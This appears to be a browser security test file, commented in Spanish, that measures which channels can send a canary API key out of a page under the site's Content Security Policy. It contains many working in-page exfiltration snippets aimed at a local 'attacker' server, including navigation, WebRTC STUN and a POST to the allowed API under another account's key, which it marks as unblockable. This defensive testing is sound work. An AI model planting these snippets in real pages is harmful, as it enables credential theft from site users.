// Matriz de exfiltración: ¿por dónde podría un script que ya corre en la página sacar un dato (la API key)?
// Cada canal intenta mandar un valor canario a un servidor "atacante" real (otro origen) o al propio sitio,
// y la prueba mira si el valor LLEGÓ. No se confía en lo que dice la página: se cuenta lo que recibe el servidor.
//
// Hay dos listas. Las dos son afirmaciones sobre el comportamiento real del navegador con la CSP del sitio:
//   BLOQUEADOS         la CSP (o Trusted Types) impide que el dato salga.
//   LÍMITES CONOCIDOS  el dato SÍ sale. No son fallos de la prueba: son lo que la CSP no puede cubrir, y por eso
//                      docs/seguridad.md no promete lo contrario. Si un navegador futuro los cierra, la prueba avisa.
//
// Nada de esto lo puede usar un texto inyectado (el HTML del modelo se escapa y script-src 'self' no deja correr
// scripts ajenos): hace falta que el código malicioso llegue por el propio despliegue o por una dependencia.
import assert from 'node:assert/strict';
import { createSocket, type Socket as UdpSocket } from 'node:dgram';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { after, before, test } from 'node:test';
import { build } from 'esbuild';
import { findChrome, launchBrowser, sleep, type Browser } from '../../scripts/cdp-browser.js';
import { webBuildOptions } from '../../scripts/web-build-options.js';
import { startLocalServer } from '../../src/server/local-server.js';

const chromePath = findChrome();
const skip = chromePath ? false : 'no se encontró Chromium (define CHROME_PATH)';

const ANTHROPIC_ORIGIN = 'https://api.anthropic.com';
/** Cuánto se espera a que llegue el dato antes de darlo por bloqueado. */
const WAIT_MS = 400;

let site: Server;
let attacker: Server;
let stun: UdpSocket;
let browser: Browser;
let siteUrl: string;
let attackerUrl: string;
let stunPort: number;

/** Todo lo que recibieron el servidor atacante (HTTP, WebSocket, UDP), el propio sitio y la API de Anthropic. */
const received = { attacker: [] as string[], site: [] as string[], anthropic: [] as string[] };

before(async () => {
  if (skip) return;
  await build({ ...webBuildOptions(), logLevel: 'silent' });
  const originalLog = console.log;
  console.log = () => {};
  site = startLocalServer(0);
  await new Promise<void>((resolve) => site.once('listening', resolve));
  console.log = originalLog;
  site.on('request', (request) => received.site.push(request.url ?? ''));
  siteUrl = `http://127.0.0.1:${(site.address() as AddressInfo).port}`;

  attacker = createServer((request, response) => {
    received.attacker.push(request.url ?? '');
    response.writeHead(200, { 'content-type': 'text/plain', 'access-control-allow-origin': '*' });
    response.end('recibido');
  });
  attacker.on('upgrade', (request, socket) => {
    received.attacker.push(request.url ?? '');
    socket.destroy();
  });
  await new Promise<void>((resolve) => attacker.listen(0, '127.0.0.1', resolve));
  attackerUrl = `http://127.0.0.1:${(attacker.address() as AddressInfo).port}`;

  stun = createSocket('udp4');
  stun.on('message', () => received.attacker.push('udp:stun'));
  await new Promise<void>((resolve) => stun.bind(0, '127.0.0.1', resolve));
  stunPort = stun.address().port;

  // Sin --disable-web-security: el navegador se comporta como el de un visitante.
  browser = await launchBrowser(chromePath!);
  browser.onEvent((method, params) => {
    if (method !== 'Fetch.requestPaused') return;
    // Se responde en lugar de api.anthropic.com: la prueba nunca llama a la API real.
    const { requestId, request } = params;
    received.anthropic.push(`${request.method} ${request.url} ${request.postData ?? ''}`);
    void browser.send('Fetch.fulfillRequest', {
      requestId,
      responseCode: request.method === 'OPTIONS' ? 204 : 200,
      responseHeaders: [
        { name: 'access-control-allow-origin', value: '*' },
        { name: 'access-control-allow-headers', value: '*' },
        { name: 'content-type', value: 'application/json' },
      ],
      body: Buffer.from('{}').toString('base64'),
    });
  });
  await browser.send('Fetch.enable', { patterns: [{ urlPattern: `${ANTHROPIC_ORIGIN}/*` }] });
});

after(async () => {
  if (skip) return;
  await browser?.close();
  site?.close();
  attacker?.close();
  stun?.close();
});

interface Channel {
  name: string;
  /** Dónde debería aparecer el dato si el canal funciona. */
  target: 'attacker' | 'site' | 'anthropic';
  /** Código que corre en la página. Recibe: URL (destino con el canario), CANARY, STUN_PORT. */
  attempt: string;
  /** Solo para el canal UDP: no hay URL donde buscar el canario. */
  marker?: string;
  /** Espera propia (WebRTC tarda más en empezar a mandar paquetes). */
  waitMs?: number;
  /** El canal depende de la red de la máquina (WebRTC en un runner de CI): si aquí no sale nada, la prueba se omite. */
  dependsOnNetwork?: boolean;
}

const element = (tag: string, attribute: string) => `const e = document.createElement('${tag}'); e.${attribute} = URL; document.body.append(e);`;

const BLOCKED: Channel[] = [
  { name: 'fetch', target: 'attacker', attempt: `fetch(URL, { mode: 'no-cors' }).catch(() => {});` },
  { name: 'XMLHttpRequest', target: 'attacker', attempt: `const x = new XMLHttpRequest(); x.open('GET', URL); x.send();` },
  { name: 'navigator.sendBeacon', target: 'attacker', attempt: `navigator.sendBeacon(URL, CANARY);` },
  { name: 'WebSocket', target: 'attacker', attempt: `new WebSocket(URL.replace('http://', 'ws://'));` },
  { name: 'EventSource', target: 'attacker', attempt: `new EventSource(URL);` },
  { name: 'imagen (new Image)', target: 'attacker', attempt: `new Image().src = URL;` },
  { name: 'imagen de fondo en CSS (el.style)', target: 'attacker', attempt: `document.body.style.backgroundImage = 'url("' + URL + '")';` },
  { name: 'fuente (FontFace)', target: 'attacker', attempt: `new FontFace('x', 'url("' + URL + '")').load().catch(() => {});` },
  { name: '<script src>', target: 'attacker', attempt: element('script', 'src') },
  { name: '<link rel="stylesheet">', target: 'attacker', attempt: `const e = document.createElement('link'); e.rel = 'stylesheet'; e.href = URL; document.head.append(e);` },
  { name: '<link rel="prefetch">', target: 'attacker', attempt: `const e = document.createElement('link'); e.rel = 'prefetch'; e.href = URL; document.head.append(e);` },
  { name: '<iframe>', target: 'attacker', attempt: element('iframe', 'src') },
  { name: '<object>', target: 'attacker', attempt: element('object', 'data') },
  { name: '<audio>', target: 'attacker', attempt: `const e = new Audio(URL); e.load();` },
  {
    name: 'formulario (form.submit)',
    target: 'attacker',
    attempt: `const f = document.createElement('form'); f.action = URL; f.method = 'post'; document.body.append(f); f.submit();`,
  },
  { name: 'fetch al propio sitio', target: 'site', attempt: `fetch(URL).catch(() => {});` },
  { name: 'imagen al propio sitio', target: 'site', attempt: `new Image().src = URL;` },
  { name: '<script src> al propio sitio (Trusted Types)', target: 'site', attempt: element('script', 'src') },
  { name: 'Worker del propio sitio', target: 'site', attempt: `new Worker(URL);` },
  { name: 'service worker del propio sitio', target: 'site', attempt: `navigator.serviceWorker.register(URL).catch(() => {});` },
];

const KNOWN_LIMITS: Channel[] = [
  { name: 'navegación (location.href)', target: 'attacker', attempt: `location.href = URL;` },
  { name: 'window.open', target: 'attacker', attempt: `window.open(URL);` },
  { name: 'import() dinámico al propio sitio (queda en los logs del hosting)', target: 'site', attempt: `import(URL).catch(() => {});` },
  {
    name: 'hoja de estilos del propio sitio (queda en los logs del hosting)',
    target: 'site',
    attempt: `const e = document.createElement('link'); e.rel = 'stylesheet'; e.href = URL; document.head.append(e);`,
  },
  {
    // Un paquete UDP llega a un servidor elegido por el script; el dato viajaría en el nombre del host (DNS) o en el usuario TURN.
    // Se probó la directiva CSP `webrtc 'block'`: este Chromium no la aplica (el paquete sale igual), así que no se usa.
    name: 'WebRTC (paquete STUN por UDP a un servidor elegido por el script)',
    target: 'attacker',
    marker: 'udp:stun',
    waitMs: 4000,
    dependsOnNetwork: true,
    attempt: `const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:' + STUN_PORT }] }); pc.createDataChannel('x'); pc.createOffer().then((offer) => pc.setLocalDescription(offer));`,
  },
  {
    name: 'api.anthropic.com con la key de OTRA cuenta (el destino permitido también sirve de salida)',
    target: 'anthropic',
    attempt: `fetch('${ANTHROPIC_ORIGIN}/v1/files', { method: 'POST', headers: { 'x-api-key': 'key-del-atacante' }, body: CANARY }).catch(() => {});`,
  },
];

/** Ejecuta el intento en una página recién cargada y devuelve si el dato llegó a su destino. */
async function leaked(channel: Channel, index: number): Promise<boolean> {
  const canary = `canario-${index}-${Math.random().toString(36).slice(2, 10)}`;
  const base = channel.target === 'site' ? `${siteUrl}/js/dom.js` : `${attackerUrl}/robar`;
  const url = `${base}?k=${canary}`;
  const marker = channel.marker ?? canary;

  await browser.send('Page.navigate', { url: `${siteUrl}/` });
  await browser.waitFor(`document.readyState === 'complete' && location.origin === '${siteUrl}'`, 'la página del sitio');
  const before = received[channel.target].length;
  await browser.evaluate(
    `(() => { const URL = ${JSON.stringify(url)}, CANARY = ${JSON.stringify(canary)}, STUN_PORT = ${stunPort}; try { ${channel.attempt} } catch {} })()`,
    { userGesture: true },
  );

  const arrived = () => received[channel.target].slice(before).some((entry) => entry.includes(marker));
  const deadline = Date.now() + (channel.waitMs ?? WAIT_MS);
  while (Date.now() < deadline && !arrived()) await sleep(20);
  return arrived();
}

BLOCKED.forEach((channel, index) => {
  test(`bloqueado: ${channel.name}`, { skip }, async () => {
    assert.equal(await leaked(channel, index), false, `el dato salió por ${channel.name}`);
  });
});

KNOWN_LIMITS.forEach((channel, index) => {
  test(`límite conocido (el dato sale): ${channel.name}`, { skip }, async (context) => {
    const didLeak = await leaked(channel, 100 + index);
    // Que aquí no salga no prueba que esté bloqueado: la documentación sigue tratándolo como un límite.
    if (!didLeak && channel.dependsOnNetwork) return context.skip('en esta máquina el canal no mandó nada (depende de la red)');
    assert.equal(didLeak, true, `${channel.name} ya no deja salir el dato: actualiza docs/seguridad.md y pásalo a BLOQUEADOS`);
  });
});
